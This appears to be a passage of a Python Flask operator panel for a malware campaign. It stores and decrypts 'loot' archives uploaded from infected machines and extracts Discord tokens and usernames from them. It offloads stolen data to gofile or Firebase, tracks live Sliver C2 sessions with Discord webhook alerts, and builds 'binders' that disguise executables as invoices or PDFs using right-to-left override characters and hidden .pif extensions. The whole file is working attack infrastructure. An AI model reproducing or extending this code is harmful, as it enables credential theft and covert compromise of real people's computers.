def fs_fetch_blob(serial: str, build: str, stamp: str) -> bytes | None:
    meta_id = f"{serial}_{build}_{stamp}"
    meta = _fs_request("GET", meta_id)
    if not meta:
        return None
    fields = _fs_fields(meta)
    try:
        chunks = int(fields.get("chunks", {}).get("integerValue", "0"))
    except ValueError:
        return None
    out = bytearray()
    for i in range(chunks):
        doc = _fs_request("GET", f"{meta_id}_c{i}")
        if not doc:
            return None
        out += base64.b64decode(_fs_str(_fs_fields(doc), "data"))
    return bytes(out)


def fs_list_metas() -> list:
    """All blob metadata docs (chunk docs excluded by their suffix)."""
    metas = []
    try:
        page = _fs_request("GET")
        for doc in (page or {}).get("documents", []):
            doc_id = doc.get("name", "").rsplit("/", 1)[-1]
            fields = _fs_fields(doc)
            if "chunks" not in fields or "_c" in doc_id.rsplit("_", 1)[-1]:
                continue
            metas.append({
                "serial": _fs_str(fields, "serial"),
                "build": _fs_str(fields, "build"),
                "stamp": _fs_str(fields, "stamp"),
                "name": _fs_str(fields, "name"),
                "size": int(fields.get("size", {}).get("integerValue", "0") or 0),
                "created": int(fields.get("created", {}).get("integerValue", "0") or 0),
            })
    except Exception:
        pass
    return metas


def _loot_decrypt(blob: bytes) -> bytes:
    """LOOT01 blob -> plaintext zip. Shape-checked before any crypto runs."""
    if len(blob) < len(LOOT_MAGIC) + LOOT_NONCE_LEN + LOOT_TAG_LEN:
        abort(400)
    if blob[:len(LOOT_MAGIC)] != LOOT_MAGIC:
        abort(400)
    nonce = blob[len(LOOT_MAGIC):len(LOOT_MAGIC) + LOOT_NONCE_LEN]
    ct = blob[len(LOOT_MAGIC) + LOOT_NONCE_LEN:]
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(_loot_gcm_key()).decrypt(nonce, ct, None)
    except Exception:
        abort(400)


def loot_machine_name(serial: str, build: str, stamp: str) -> str | None:
    """Human name for a machine: Discord account name if the collector found
    one, else the hostname. Derived by decrypting + unzipping the blob once,
    then cached in a .name sidecar so listings never re-decrypt."""
    blob_path = LOOT / serial / build / f"{stamp}.loot"
    sidecar = blob_path.with_suffix(".name")
    try:
        if sidecar.is_file():
            cached = sidecar.read_text(errors="replace").strip()
            return cached or None
    except OSError:
        pass
    try:
        blob = blob_path.read_bytes()
    except OSError:
        return None
    try:
        plain = _loot_decrypt(blob)
    except Exception:
        return None

    name = None
    import tempfile
    import zipfile as zf
    with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tf:
        tf.write(plain)
        tmp = tf.name
    try:
        # Python's zipfile refuses the collector's miniz zips (overlapping
        # local headers); unzip reads them fine.
        import subprocess
        disc = subprocess.run(["unzip", "-p", tmp, "accounts/discord.json"],
                              capture_output=True, timeout=10)
        if disc.returncode == 0 and disc.stdout.strip():
            import json
            try:
                data = json.loads(disc.stdout)
                for tok in data.get("tokens", []):
                    if tok.get("username") or tok.get("global_name"):
                        name = tok.get("global_name") or tok.get("username")
                        break
            except (ValueError, AttributeError):
                pass
        if not name:
            sysj = subprocess.run(["unzip", "-p", tmp, "system.json"],
                                  capture_output=True, timeout=10)
            if sysj.returncode == 0 and sysj.stdout.strip():
                import json
                try:
                    for row in json.loads(sysj.stdout).get("rows", []):
                        if row.get("key") == "computer" and row.get("value"):
                            name = row["value"]
                            break
                except (ValueError, AttributeError):
                    pass
    finally:
        os.unlink(tmp)
    try:
        sidecar.write_text(name or "", encoding="utf-8")
    except OSError:
        pass
    return name


def loot_machines() -> list:
    """One entry per machine (volserial dir): blob count, sizes, last seen."""
    out = []
    try:
        for d in sorted(Path(LOOT).iterdir()):
            if not d.is_dir():
                continue
            builds = []
            total = 0
            count = 0
            newest = 0
            try:
                for bd in sorted(d.iterdir()):
                    if not bd.is_dir():
                        continue
                    blobs = [(f.name, f.stat().st_size, f.stat().st_mtime)
                             for f in bd.iterdir() if f.is_file() and f.suffix == ".loot"]
                    if blobs:
                        builds.append({"build": bd.name, "blobs": blobs,
                                       "size": sum(s for _, s, _ in blobs)})
                        count += len(blobs)
                        total += sum(s for _, s, _ in blobs)
                        newest = max(newest, max(m for _, _, m in blobs))
            except OSError:
                continue
            if count:
                latest_build, latest_stamp = "", ""
                for b in builds:
                    for bname, _, _ in b["blobs"]:
                        if not latest_stamp or bname > latest_stamp:
                            latest_stamp = bname.replace(".loot", "")
                            latest_build = b["build"]
                # A name-derivation failure must never eat the machine entry —
                # the listing falls back to the serial.
                try:
                    name = loot_machine_name(d.name, latest_build, latest_stamp)
                except Exception:
                    name = None
                out.append({"serial": d.name, "name": name, "count": count,
                            "total": total, "newest": newest,
                            "when": time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(newest)),
                            "builds": builds})
    except OSError:
        pass

    # Remote-held blobs (gofile index, Storage bucket or Firestore fallback),
    # grouped exactly like the local ones so the page renders the same.
    remote = []
    if gofile_enabled():
        for entry in _index_load().values():
            remote.append(entry)
    elif storage_enabled():
        remote = gs_list_items()
    elif firebase_enabled():
        remote = fs_list_metas()
    if remote:
        by_serial = {m["serial"]: m for m in out}
        for meta in remote:
            serial = meta["serial"] or "?"
            machine = by_serial.get(serial)
            if machine is None:
                machine = {"serial": serial, "name": meta["name"] or None,
                           "count": 0, "total": 0, "newest": 0,
                           "when": "", "builds": []}
                by_serial[serial] = machine
                out.append(machine)
            if not machine["name"] and meta["name"]:
                machine["name"] = meta["name"]
            bdir = next((b for b in machine["builds"] if b["build"] == meta["build"]), None)
            if bdir is None:
                bdir = {"build": meta["build"], "blobs": [], "size": 0}
                machine["builds"].append(bdir)
            bdir["blobs"].append((meta["stamp"] + ".loot", meta["size"], meta["created"]))
            bdir["size"] += meta["size"]
            machine["count"] += 1
            machine["total"] += meta["size"]
            machine["newest"] = max(machine["newest"], meta["created"])
            machine["when"] = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(machine["newest"]))
    return out


@app.route("/loot/<build>/<serial>/<stamp>", methods=["POST"])
def loot_upload(build, serial, stamp):
    """Chain-side upload. Nginx key-gated; re-verified here. Atomic write."""
    if not _loot_key_ok():
        abort(403)
    if not (PATTERN.fullmatch(build) and LOOT_SERIAL_RE.fullmatch(serial)
            and LOOT_STAMP_RE.fullmatch(stamp)):
        abort(400)
    data = request.get_data()
    if not data or len(data) > 64 * 1024 * 1024:
        abort(400)
    d = LOOT / serial / build
    try:
        d.mkdir(parents=True, exist_ok=True)
        target = d / f"{stamp}.loot"
        tmp = d / f"{stamp}.{os.getpid()}.part"
        tmp.write_bytes(data)
        os.replace(tmp, target)
    except OSError:
        abort(500)
    _notify("loot", f"loot: {serial} {build} {stamp} ({len(data)} bytes)")

    # Offload: when an offload backend is configured, the blob leaves this
    # disk right after it lands. The name is derived here once (we hold the
    # bytes) and stored alongside so listings never need to fetch blobs.
    if gofile_enabled():
        try:
            name = loot_machine_name(serial, build, stamp) or ""
            uploaded = gofile_upload(f"{serial}_{build}_{stamp}.loot", data)
            if uploaded and uploaded.get("downloadPage"):
                index = _index_load()
                index[f"{serial}/{build}/{stamp}"] = {
                    "serial": serial, "build": build, "stamp": stamp,
                    "name": name, "size": len(data),
                    "url": uploaded["downloadPage"],
                    "id": uploaded.get("id", ""),
                    "created": int(time.time()),
                }
                _index_save(index)
                for p in (target, target.with_suffix(".name")):
                    try:
                        p.unlink()
                    except OSError:
                        pass
        except Exception:
            pass   # local copy stays as the fallback
    elif storage_enabled() or firebase_enabled():
        try:
            name = loot_machine_name(serial, build, stamp) or ""
            if storage_enabled():
                stored = gs_store_blob(serial, build, stamp, name, data)
            else:
                stored = fs_store_blob(serial, build, stamp, name, data)
            if stored:
                for p in (target, target.with_suffix(".name")):
                    try:
                        p.unlink()
                    except OSError:
                        pass
        except Exception:
            pass   # local copy stays as the fallback
    return "", 201


# --- hits -----------------------------------------------------------------
# A "hit" is a new sliver session. The panel only tails the server log: it
# never talks to sliver, so it cannot interfere with a running session.

_hits_lock = threading.Lock()


def _hits_load() -> list:
    try:
        data = json.loads(HITS_FILE.read_text())
        return data if isinstance(data, list) else []
    except (OSError, ValueError):
        return []


def _hits_save(hits: list) -> None:
    try:
        HITS_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = HITS_FILE.with_suffix(".tmp")
        tmp.write_text(json.dumps(hits[-HITS_MAX:], indent=1))
        os.replace(tmp, HITS_FILE)
    except OSError:
        pass


NOTES_FILE = ROOT / "logs" / "notes.json"


def _notes_load() -> dict:
    try:
        data = json.loads(NOTES_FILE.read_text())
        return data if isinstance(data, dict) else {}
    except (OSError, ValueError):
        return {}


def _notes_save(notes: dict) -> None:
    try:
        NOTES_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = NOTES_FILE.with_suffix(".tmp")
        tmp.write_text(json.dumps(notes, indent=1, sort_keys=True))
        os.replace(tmp, NOTES_FILE)
    except OSError:
        pass


def _notify(kind: str, text: str) -> None:
    """Discord webhook alert, fire-and-forget: never blocks or fails a request.

    Per-kind webhook wins (DISCORD_WEBHOOK_HITS / _LOOT / _ROTATE), the shared
    DISCORD_WEBHOOK is the fallback, empty everywhere means silent.
    """
    c = conf()
    url = (c.get("DISCORD_WEBHOOK_" + kind.upper())
           or c.get("DISCORD_WEBHOOK") or "").strip()
    if not url:
        return
    def post():
        try:
            body = json.dumps({"content": text[:1900]}).encode()
            req = urllib.request.Request(
                url, data=body, headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=5).read()
        except Exception:
            pass
    threading.Thread(target=post, daemon=True).start()


def _hits_append(session_id: str, ts: float, ip: str) -> None:
    with _hits_lock:
        hits = _hits_load()
        if any(h.get("session") == session_id for h in hits):
            return
        hits.append({"session": session_id, "ts": ts, "ip": ip,
                     "last_seen": ts, "name": "", "serial": ""})
        _hits_save(hits)
    _notify("hits", f"new hit: session {session_id[:12]} from {ip or '?'}")


def _hits_touch(ip: str, ts: float) -> None:
    """A check-in request from this IP refreshes the newest session from it.

    Only the latest session started before the request gets the update -
    older sessions from the same NAT address must not look alive.
    """
    if not ip:
        return
    with _hits_lock:
        hits = _hits_load()
        target = None
        for h in hits:
            if h.get("ip") != ip or float(h.get("ts") or 0) > ts:
                continue
            if target is None or float(h.get("ts") or 0) > float(target.get("ts") or 0):
                target = h
        if target is not None and ts > float(target.get("last_seen") or 0):
            target["last_seen"] = ts
            _hits_save(hits)


def hits_watcher() -> None:
    """Daemon: tail sliver.log for new sessions, read-only, 5 s poll.

    Bounded by design - it only ever reads the bytes appended since the last
    pass (last 5 MB on first run) and keeps the newest HITS_MAX records.
    """
    offset = 0
    partial = b""
    last_ip = ""
    try:
        offset = max(0, SLIVER_LOG.stat().st_size - 5 * 1024 * 1024)
    except OSError:
        pass
    while True:
        try:
            size = SLIVER_LOG.stat().st_size
            if size < offset:
                offset, partial = 0, b""
            if size > offset:
                with open(SLIVER_LOG, "rb") as f:
                    f.seek(offset)
                    chunk = f.read(size - offset)
                offset = size
                lines = (partial + chunk).split(b"\n")
                partial = lines.pop()
                for line in lines:
                    text = line.decode("utf-8", "replace")
                    ipm = IP_RE.search(text)
                    if ipm:
                        ip = ipm.group(1)
                        last_ip = ip
                        ts_req = datetime.strptime(
                            text[text.find("[") + 1:text.find("Z]")],
                            "%Y-%m-%dT%H:%M:%S").replace(tzinfo=timezone.utc).timestamp() \
                            if "Z]" in text else 0
                        if ts_req:
                            _hits_touch(ip, ts_req)
                    m = SESSION_RE.search(text)
                    if not m:
                        continue
                    ts = datetime.strptime(m.group(1), "%Y-%m-%dT%H:%M:%S") \
                        .replace(tzinfo=timezone.utc).timestamp()
                    _hits_append(m.group(2), ts, last_ip)
        except OSError:
            pass
        time.sleep(5)


def _nearest_machine(ts: float, machines: list) -> tuple:
    """(name, serial) of the loot machine uploaded closest to the hit time."""
    best = None
    for m in machines:
        newest = m.get("newest") or 0
        if not newest:
            continue
        delta = abs(newest - ts)
        if delta <= HITS_MATCH_WINDOW and (best is None or delta < best[0]):
            best = (delta, m)
    if best is None:
        return ("", "")
    m = best[1]
    return (m.get("name") or "", m.get("serial") or "")


def hits_entries() -> list:
    machines = loot_machines()   # outside the lock: it can decrypt blobs
    with _hits_lock:
        hits = _hits_load()
        changed = False
        for h in hits:
            if h.get("resolved"):
                continue
            name, serial = _nearest_machine(float(h.get("ts") or 0), machines)
            h["name"], h["serial"], h["resolved"] = name, serial, True
            changed = True
        if changed:
            _hits_save(hits)
    out = []
    for h in hits:
        entry = dict(h)
        try:
            entry["when"] = datetime.fromtimestamp(float(h["ts"]), SOFIA) \
                .strftime("%Y-%m-%d %H:%M:%S %Z")
        except (KeyError, ValueError, OSError):
            entry["when"] = "?"
        if h.get("name"):
            entry["label"] = h["name"] + (f" ({h['serial']})" if h.get("serial") else "")
        elif h.get("serial"):
            entry["label"] = f"Machine {h['serial']}"
        else:
            entry["label"] = "unknown machine"
        entry["ip"] = h.get("ip") or "?"
        try:
            seen = float(h.get("last_seen") or h.get("ts") or 0)
            entry["seen"] = datetime.fromtimestamp(seen, SOFIA).strftime("%H:%M:%S")
            age = time.time() - seen
            entry["alive"] = age < 300
            entry["state"] = "alive" if age < 300 else ("idle" if age < 1800 else "dead")
        except (KeyError, ValueError, OSError):
            entry["seen"], entry["alive"], entry["state"] = "?", False, "dead"
        out.append(entry)
    return sorted(out, key=lambda h: float(h.get("ts") or 0), reverse=True)


@app.route("/hits")
@login_required
def hits():
    q = (request.args.get("q") or "").strip()
    state = (request.args.get("state") or "").strip()
    entries = hits_entries()
    if q:
        ql = q.lower()
        entries = [h for h in entries
                   if ql in h["label"].lower() or ql in h["session"].lower()
                   or ql in str(h.get("ip", "")).lower()]
    if state in ("alive", "idle", "dead"):
        entries = [h for h in entries if h.get("state") == state]
    return render_template("hits.html", entries=entries, q=q, state=state)


@app.route("/hits/export.csv")
@login_required
def hits_export():
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["when_sofia", "utc_epoch", "session", "name", "serial",
                "ip", "last_seen_sofia"])
    for h in hits_entries():
        w.writerow([h.get("when", ""), h.get("ts", ""), h.get("session", ""),
                    h.get("name", ""), h.get("serial", ""), h.get("ip", ""),
                    h.get("seen", "")])
    return Response(buf.getvalue(), mimetype="text/csv",
                    headers={"Content-Disposition": "attachment; filename=hits.csv"})


@app.route("/stats")
@login_required
def stats():
    return render_template("stats.html", s=stats_data())


@app.route("/machines")
@login_required
def machines_page():
    machines = loot_machines()
    hits_list = hits_entries()
    by_serial = {}
    for h in hits_list:
        if h.get("serial"):
            by_serial.setdefault(h["serial"], []).append(h)
    rows = []
    for m in machines:
        hs = by_serial.pop(m["serial"], [])
        events = [(float(h.get("ts") or 0), "hit", h["when"], h["session"][:12])
                  for h in hs]
        for b in m.get("builds", []):
            for fname, fsize, fmtime in b.get("blobs", []):
                try:
                    when = datetime.fromtimestamp(fmtime, SOFIA).strftime("%Y-%m-%d %H:%M:%S %Z")
                except (ValueError, OSError):
                    when = "?"
                events.append((fmtime, "loot", when, f"{b['build']}/{fname} ({fsize} B)"))
        events.sort(reverse=True)
        rows.append({"machine": m, "hits": hs, "events": events[:50]})
    unknown = [h for h in hits_list if not h.get("serial")]
    return render_template("machines.html", rows=rows, unknown=unknown,
                           notes=_notes_load())


@app.route("/machines/<serial>/note", methods=["POST"])
@login_required
def machine_note(serial):
    if not LOOT_SERIAL_RE.fullmatch(serial):
        abort(400)
    note = (request.form.get("note") or "").strip()[:500]
    tags = [t.strip()[:20] for t in (request.form.get("tags") or "").split(",")
            if t.strip()][:8]
    notes = _notes_load()
    if note or tags:
        notes[serial] = {"note": note, "tags": tags}
    else:
        notes.pop(serial, None)
    _notes_save(notes)
    return redirect(url_for("machines_page"))


@app.route("/loot")
@login_required
def loot():
    return render_template("loot.html", machines=loot_machines(),
                           gofile_password=gofile_password(),
                           gofile_active=gofile_enabled())


@app.route("/loot/decrypt", methods=["POST"])
@login_required
def loot_decrypt():
    """Operator tool: blob downloaded from gofile -> decrypted zip here."""
    f = request.files.get("blob")
    if not f or not f.filename:
        abort(400)
    data = f.read()
    if not data or len(data) > 64 * 1024 * 1024:
        abort(400)
    plain = _loot_decrypt(data)
    return send_file(io.BytesIO(plain), as_attachment=True,
                     download_name="loot_decrypted.zip", mimetype="application/zip")


@app.route("/loot/download/<build>/<serial>/<stamp>")
@login_required
def loot_download(build, serial, stamp):
    """Operator download: decrypt-on-request, ciphertext never leaves here
    unencrypted at rest. Auth is the panel login — the browser has no key."""
    if not (PATTERN.fullmatch(build) and LOOT_SERIAL_RE.fullmatch(serial)
            and LOOT_STAMP_RE.fullmatch(stamp)):
        abort(400)
    path = LOOT / serial / build / f"{stamp}.loot"
    blob = None
    try:
        if path.is_file():
            blob = path.read_bytes()
    except OSError:
        blob = None
    if blob is None:
        entry = _index_load().get(f"{serial}/{build}/{stamp}")
        if entry and entry.get("url"):
            # Offloaded to gofile: the operator downloads it there (the page
            # shows the password) and decrypts it through /loot/decrypt.
            return redirect(entry["url"])
    if blob is None and storage_enabled():
        blob = gs_fetch_blob(serial, build, stamp)
    if blob is None and firebase_enabled():
        blob = fs_fetch_blob(serial, build, stamp)
    if blob is None:
        abort(404)
    plain = _loot_decrypt(blob)
    resp = send_file(io.BytesIO(plain), as_attachment=True,
                     download_name=f"loot_{serial}_{stamp}.zip",
                     mimetype="application/zip")
    return resp


@app.route("/loot/delete/<build>/<serial>/<stamp>", methods=["POST"])
@admin_required
def loot_delete(build, serial, stamp):
    """Drop one loot blob: local ciphertext, its name cache and the index
    entry. Remote offload copies (gofile / Firebase) are not touched."""
    if not (PATTERN.fullmatch(build) and LOOT_SERIAL_RE.fullmatch(serial)
            and LOOT_STAMP_RE.fullmatch(stamp)):
        abort(400)
    key = f"{serial}/{build}/{stamp}"
    removed = False
    for path in (LOOT / serial / build / f"{stamp}.loot",
                 LOOT / serial / build / f"{stamp}.name"):
        try:
            path.unlink()
            removed = True
        except OSError:
            pass
    index = _index_load()
    if key in index:
        del index[key]
        _index_save(index)
        removed = True
    for d in (LOOT / serial / build, LOOT / serial):
        try:
            d.rmdir()
        except OSError:
            pass
    flash("Loot entry deleted." if removed else "Nothing to delete.",
          "ok" if removed else "bad")
    return redirect(url_for("loot"))


@app.route("/users", methods=["GET", "POST"])
@admin_required
def users_page():
    if request.method == "POST":
        action = request.form.get("action", "")
        username = (request.form.get("username") or "").strip()
        users = load_users()
        if action == "add":
            role = request.form.get("role", "operator")
            password = request.form.get("password", "")
            if not re.fullmatch(r"[A-Za-z0-9_.-]{2,32}", username):
                flash("Username: 2-32 chars, letters/digits/_.-", "bad")
            elif len(password) < 8:
                flash("Password needs at least 8 characters.", "bad")
            elif role not in ("admin", "operator"):
                flash("Unknown role.", "bad")
            else:
                users[username] = {"hash": _hash_pw(password), "role": role}
                save_users(users)
                flash(f"User {username} added ({role}).", "ok")
                return redirect(url_for("users_page"))
        elif action == "delete":
            if username == session.get("user"):
                flash("You cannot delete your own account.", "bad")
            else:
                users.pop(username, None)
                save_users(users)
                flash(f"User {username} removed.", "ok")
                return redirect(url_for("users_page"))
    return render_template("users.html", users=load_users(), me=session.get("user"))


# --- binders -----------------------------------------------------------------

def current_build_id() -> str:
    manifest_path = PAYLOAD / "manifest.txt"
    if not manifest_path.is_file():
        return ""
    for line in manifest_path.read_text().splitlines():
        if line.startswith("build="):
            return line.partition("=")[2].strip()
    return ""


def rendered_form(filename: str) -> str:
    # U+202E: everything after the marker renders right-to-left.
    RTL = "\u202e"
    pre, _, post = filename.partition(RTL)
    return pre + post[::-1] if post else filename


_EXT_TYPES = {"pdf": "pdf", "docx": "docx", "xlsx": "xlsx", "pptx": "pptx",
              "png": "png", "mp4": "mp4", "xml": "xml", "ppt": "ppt",
              "exe": "exe", "scr": "scr", "jar": "jar"}


def sniff_decoy(filename: str, data: bytes) -> str:
    """Binder type from the uploaded bytes first, the extension second."""
    ext = os.path.splitext(filename)[1].lower().lstrip(".")
    if data[:4] == b"%PDF":
        return "pdf"
    if data[:8] == b"\x89PNG\r\n\x1a\n":
        return "png"
    if len(data) > 12 and data[4:8] == b"ftyp":
        return "mp4"
    if data[:2] == b"PK":
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as z:
                names = z.namelist()
            if any(n.startswith("word/") for n in names):
                return "docx"
            if any(n.startswith("xl/") for n in names):
                return "xlsx"
            if any(n.startswith("ppt/") for n in names):
                return "pptx"
            if any(n.endswith(".class") for n in names):
                return "jar"
        except (zipfile.BadZipFile, OSError):
            pass
    return _EXT_TYPES.get(ext, "pdf")


def binder_builds() -> list:
    out = []
    pattern = re.compile(r"^rbh-[0-9]{8}-[0-9]{4}$")
    base = PAYLOAD
    if not base.is_dir():
        return out
    for d in sorted(base.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
        if not pattern.fullmatch(d.name) or not d.is_dir():
            continue
        bdir = d / "binders"
        if not bdir.is_dir():
            continue
        for f in sorted(bdir.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True):
            out.append({
                "build": d.name,
                "file": f.name,
                "rendered": rendered_form(f.name),
                "size": f.stat().st_size,
                "mtime": f.stat().st_mtime,
            })
    return out


@app.route("/binders")
@login_required
def binders_page():
    return render_template("binders.html", builds=binder_builds(),
                           build=current_build_id(),
                           types=sorted(BINDER_TYPES))


@app.route("/binders/build", methods=["POST"])
@login_required
def binders_build():
    error = ""
    decoy = request.files.get("decoy")
    decoy_name = os.path.basename(decoy.filename.replace("\\", "/")) if decoy and decoy.filename else ""
    decoy_data = decoy.read() if decoy_name else b""

    # Auto-detect from the file's content (with the extension as fallback);
    # the form's advanced fields override when filled.
    detected = sniff_decoy(decoy_name, decoy_data) if decoy_name else ""
    btype = (request.form.get("type") or "").strip() or detected
    name = (request.form.get("name") or "").strip() or decoy_name
    if btype == "jar" and name and not name.lower().endswith(".jar"):
        name += ".jar"

    if btype not in BINDER_TYPES:
        error = "Unknown binder type."
    elif btype != "jar" and not decoy_name:
        error = "No decoy file uploaded."
    elif not name or "." not in name:
        error = "Display name needs a fake extension, e.g. Invoice.pdf."
    elif btype == "jar" and not name.lower().endswith(".jar"):
        error = "Jar binder display name must end in .jar, e.g. Sodium-0.5.8.jar."
    elif "/" in name or "\\" in name or "\x00" in name:
        error = "Invalid display name."

    build_id = current_build_id()
    if not error and not build_id:
        error = "No published build - hit rotate on the dashboard first."

    result_file = ""
    result_rendered = ""
    log = ""
    if not error:
        if not BUILD_LOCK.acquire(blocking=False):
            flash("A build is already running - wait for it to finish.", "bad")
            return redirect(url_for("binders_page"))
        try:
            # Decoy lands under a fresh uuid so operator uploads never collide.
            udir = DECOYS / uuid.uuid4().hex
            udir.mkdir(parents=True, exist_ok=True)
            decoy_path = ""
            if decoy_name:
                decoy_path = str(udir / decoy_name)
                Path(decoy_path).write_bytes(decoy_data)

            if btype == "jar":
                cmd = ["bash", str(BUILD_JAR_BINDER), "--name", name, "--build", build_id]
                if decoy_path:
                    cmd += ["--decoy", decoy_path]
            else:
                cmd = ["bash", str(BUILD_BINDER), "--type", btype, "--fetch",
                       "--decoy", decoy_path, "--name", name, "--build", build_id]
            proc = subprocess.run(cmd, cwd=str(ROOT), capture_output=True, text=True, timeout=600)
            log = strip_warnings((proc.stdout + proc.stderr).strip())
            if proc.returncode != 0:
                error = "Binder build failed - see the log below."
        finally:
            BUILD_LOCK.release()

    if not error:
        try:
            bdir = PAYLOAD / build_id / "binders"
            files = [p for p in bdir.iterdir() if p.is_file()]
            if not files:
                error = "Binder build produced no output — see the log below."
            else:
                newest = max(files, key=lambda p: p.stat().st_mtime)
                # .pif twin: Explorer always hides that extension and the
                # association runs the PE itself, so "Invoice.pdf.pif" reads
                # as "Invoice.pdf" with no RTLO and no target line. Same
                # bytes, so the .exe form stays available too.
                pif = bdir / (name + ".pif")
                if not pif.exists():
                    shutil.copy2(newest, pif)
                result_file = pif.name
                result_rendered = name
        except (OSError, ValueError):
            error = "Binder build produced no output — see the log below."

    return render_template("binders.html", builds=binder_builds(),
                           build=build_id, types=sorted(BINDER_TYPES),
                           error=error, success=not error and bool(result_file),
                           result_file=result_file,
                           result_rendered=result_rendered,
                           result_build=build_id, log=log[-2000:])


@app.route("/binders/download-zip/<build>/<path:fname>")
@login_required
def binders_download_zip(build, fname):
    """Same file, wrapped in a zip: browsers strip the RTLO override from
    download names, but the name inside the archive survives extraction."""
    if not PATTERN.fullmatch(build) or not fname or "/" in fname or "\\" in fname:
        abort(404)
    path = PAYLOAD / build / "binders" / fname
    if not str(path.resolve()).startswith(str((PAYLOAD / build / "binders").resolve()) + os.sep):
        abort(404)
    if not path.is_file():
        abort(404)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.write(path, fname)
    buf.seek(0)
    return send_file(buf, as_attachment=True, download_name=fname + ".zip",
                     mimetype="application/zip")


@app.route("/binders/download/<build>/<path:fname>")
@login_required
def binders_download(build, fname):
    if not PATTERN.fullmatch(build) or not fname or "/" in fname or "\\" in fname:
        abort(404)
    path = PAYLOAD / build / "binders" / fname
    resolved = path.resolve()
    if not str(resolved).startswith(str((PAYLOAD / build / "binders").resolve()) + os.sep):
        abort(404)
    if not path.is_file():
        abort(404)
    return send_file(path, as_attachment=True)


@app.route("/binders/delete/<build>/<path:fname>", methods=["POST"])
@admin_required
def binders_delete(build, fname):
    if not PATTERN.fullmatch(build) or not fname or os.path.basename(fname) != fname:
        abort(400)
    path = PAYLOAD / build / "binders" / fname
    resolved = path.resolve()
    if not str(resolved).startswith(str((PAYLOAD / build / "binders").resolve()) + os.sep):
        abort(400)
    try:
        path.unlink()
        flash(f"Deleted binder {fname}.", "ok")
    except OSError:
        flash(f"Could not delete binder {fname}.", "bad")
    return redirect(url_for("binders_page"))


@app.errorhandler(404)
def nf(_):
    return Response("not found", status=404)


@app.errorhandler(403)
def forbidden(_):
    return Response("not allowed - ask an admin for access", status=403)


if __name__ == "__main__":
    # Threaded: a rotate or binder build holds its request for a minute or
    # more, and the single-threaded dev server made the whole UI look hung.
    threading.Thread(target=hits_watcher, daemon=True).start()
    threading.Thread(target=rotation_watchdog, daemon=True).start()
    app.run(host="127.0.0.1", port=8080, threaded=True)
